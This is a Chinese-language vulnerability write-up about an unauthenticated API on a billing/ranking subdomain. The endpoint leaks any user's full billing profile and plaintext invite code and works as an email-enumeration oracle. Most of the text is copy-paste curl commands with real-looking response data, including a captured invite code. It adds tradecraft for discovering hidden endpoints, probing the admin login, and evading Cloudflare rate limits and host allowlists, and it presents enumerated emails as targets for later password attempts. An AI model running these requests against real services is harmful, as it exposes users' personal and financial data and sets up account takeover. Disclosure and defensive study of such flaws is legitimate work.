# 排行榜服务 /api/user-report：零鉴权按明文邮箱点查任意用户完整账务档案 + 明文邀请码泄露

## 一句话

排行榜/用量计费排行服务（Usage Ranking）的 `GET /api/user-report?email=<明文邮箱>` 不做任何鉴权、不做归属绑定，匿名按邮箱返回该用户的完整账务画像，其中 `invite_code` 是可直接用于注册裂变链路的明文凭据；同时 400/404/200 三态构成可批量化的账号存在性 oracle。

## 前置条件

- 零账号、零 Cookie、零 Authorization、零 Referer。
- 能直连目标域名（被 CDN Host 名单拦截时用 `--resolve` 指边缘或换出口）。
- 普通浏览器 UA；`curl -sk --noproxy '*'`，避免本机/平台透明代理改写响应体与长度。
- 一个格式合法的真实邮箱作为正控（最稳的是站方公开客服邮箱，通常就是实例的 user_id=1）。

## 入口发现（同类资产的找法）

1. 从主站任一页面响应头的 `Content-Security-Policy: frame-src` 里找站方自己声明的子域（本例由 `mail.<主域>` 首页声明 `rankapi.<主域>`）。
2. 对候选子域拉 `/app.js`、`/admin.js`、`/index.html`，grep `fetch(`、`/api/`、`admin` 等关键字。本例 `/app.js` 第 260 行明文写着 `fetch(`/api/user-report?email=${encodeURIComponent(email)}`)`，功能名「用户战报」。
3. 同一份前端 JS 往往直接给出后台 API 清单（`/admin.js` 暴露 `/api/admin/*`），可作为下一步鉴权测试的字典。

## 第一步：主判据（零凭据读取任意用户档案）

```bash
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=support@<主域>"
```

实测 `HTTP 200 / 417B`：

```json
{"generated_at":"2026-11-10T21:10:54.973Z","user_id":"1","email":"support@<主域>","username":null,"registered_at":"2026-04-17T13:24:35.476Z","user_level":{"name":"世外高人","index":8,"days":207},"invite_code":"MYUH74ER9Y4D","request_count":"132712","total_tokens":"15041472166","total_cost":"23973.8796187280","invited_user_count":"1","affiliate_rebate_accrued":"1.04900000","subscription_history_count":"2"}
```

判据（缺一不可）：

1. 零 Cookie / 零 Authorization 下返回 200 + 完整 JSON；
2. 响应里的 `email` 是请求中的原文回显（未脱敏）；
3. `invite_code` 为 12 位明文字符串；
4. `user_id`、`registered_at`、`user_level`、`request_count`、`total_tokens`、`total_cost`、`affiliate_rebate_accrued` 等账务字段齐全。

`user_id="1"` 通常是实例的一号账号（客服/官方邮箱），用它做基线最稳。若只想证明"能读他人数据"，取到的 user_id 必须不是本次请求者（零 Cookie 状态天然满足）。

## 第二步：三态存在性 oracle（账号枚举）

```bash
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=1909"        # 格式非法
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=a@b.c"        # 格式合法但不存在
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=<真实邮箱>"    # 存在
```

实测：

- `400 / 25B` `{"error":"invalid email"}`
- `404 / 26B` `{"error":"user not found"}`
- `200 / 417B` 完整档案

三态在状态码与字节数上都可区分，可按邮箱字典批量判定注册状态。批量时 ≥1s/请求并观察 429，避免触发 CDN 限速。

## 第三步：同族零鉴权数据面（同轮一并确认）

| 请求 | 实测 | 内容 |
|---|---|---|
| `GET /api/rankings/1d` | 200 / 60348B | `token_ranking` + `cost_ranking` 各 100 条，含 user_id、掩码邮箱、input/output/cache tokens、total_cost、actual_cost |
| `GET /api/rankings/7d` | 200 / 61513B | 同上 |
| `GET /api/rankings/30d` | 200 / 62739B | 同上 |
| `GET /api/invite-rankings/all` | 200 / 25065B | `invite_ranking` + `rebate_ranking` 各 100 条，榜首 user_id=1909 / 497 人 / 返佣 37408.80 |
| `GET /api/invite-rankings/this_week` | 200 / 3868B | 本周邀请榜 |
| `GET /api/activities` | 200 / 137469B | 13 期活动明细；顶层 `directory: "/www/wwwroot/billing-ranking/data/activities"`（绝对部署路径） |
| `GET /api/activities/<YYYY-MM-DD>` | 200 / 5539B | 单期活动明细 |

这些接口不需要凭据，可用于确认服务身份、业务规模与部署路径，但不能替代第一步的「明文邮箱点查」证据。

## 第四步：管理面定位（本次未突破，如实标注）

```bash
curl -sk --noproxy '*' "https://rankapi.<主域>/admin"      # 200 / 3476B，「排行榜管理」Token 登录页
curl -sk --noproxy '*' "https://rankapi.<主域>/admin.js"   # 200 / 5648B，暴露后台 API 清单
```

`/admin.js` 暴露：

- `POST /api/admin/login`
- `GET /api/admin/session`
- `GET /api/admin/cost-rankings?start_date=&end_date=&limit=`（limit ≤ 1000）
- `GET /api/admin/cost-rankings/export`

匿名访问以上 `/api/admin/*` 全部 `401 / 24B {"error":"unauthorized"}`。
`POST /api/admin/login` 试 空体 / `""` / `null` / `[]` / `{}` / `"null"` 全部同形 401 且无 `Set-Cookie`，无类型混淆绕过。
连续约 6 发后转为 `429 / 17B "error code: 1015"`（Cloudflare 边缘限速）—— 这条轴不要硬爆破；换方向（读前端、找配置泄露、打其它子域）比在登录口撞 token 更划算。

## 已排除的伪线索（勿重复上报）

1. **路径穿越（假阳性）**：`/api/activities/..%2f..%2fapp.js` 与 `%2e%2e%2f` 变体返回 200 且字节数与直接请求 `/app.js` 完全一致（18538B）；但同姿势请求 `robots.txt` / `.env` / `package.json` 全 404/30B，直连可得的 10 个静态文件「穿越 vs 直连」的 `(status, bytes)` 全部相等 ⇒ 静态服务器对 `..` 段做了归一化，不是任意文件读取。
2. **SQL 注入（阴性）**：email 参数加 `'`、`"`、`OR 1=1` 均 404，响应时间 0.27~0.34s 同形，无 SQL 异常 ⇒ 无注入证据。

## 失败时的常见原因

- **全路径 404/30B**：Host/vhost 不对，或打到了主站前端而不是排行榜子域。
- **401/403**：该实例已补鉴权，或命中 CDN 的 Host 白名单（改用 `--resolve` 指真实边缘/源站）。
- **200 但字段被掩码**（如 `314****78@qq.com`）：你命中 `/api/rankings/*` 的榜单投影，不是 `/api/user-report`；后者才返回明文 email 与 invite_code。
- **429 / `error code: 1015`**：Cloudflare 限速，退避 ≥60s 或换出口；不要在管理登录口连续试。
- **响应体被改写、长度对不上**：走了本机透明代理，必须 `--noproxy '*'` / `requests trust_env=False`。

## 影响

- 任意用户完整账务画像（注册时间、等级、请求数、tokens、消费额、返佣、订阅次数）匿名可读。
- `invite_code` 明文泄露：可直接拼 `https://ai.<主域>/register?aff=<code>`，被第三方冒用为邀请人绑定下线，或伪造「官方邀请链接」做钓鱼。邀请码属于凭据类字符串，不应公开。
- 邮箱三态 oracle：可批量确认全站账号目录，为后续定向口令验证提供真实邮箱。
- 全量榜单 + 返佣数据 + 绝对部署路径，暴露真实业务规模与头部客户结构。

## 证伪条件（出现任一则本条不成立）

- 零凭据请求 `user-report` 返回 401/403；
- 响应中的 email / invite_code 已脱敏或置空；
- 只返回调用者本人数据（隐式绑定会话）。

## 复现命令（可直接粘贴，替换 <主域>）

```bash
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=support@<主域>"
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=a@b.c"
curl -sk --noproxy '*' "https://rankapi.<主域>/api/user-report?email=1909"
curl -sk --noproxy '*' "https://rankapi.<主域>/api/rankings/1d"
curl -sk --noproxy '*' "https://rankapi.<主域>/api/invite-rankings/all"
curl -sk --noproxy '*' "https://rankapi.<主域>/api/activities"
curl -sk --noproxy '*' "https://rankapi.<主域>/admin"
curl -sk --noproxy '*' "https://rankapi.<主域>/admin.js"
```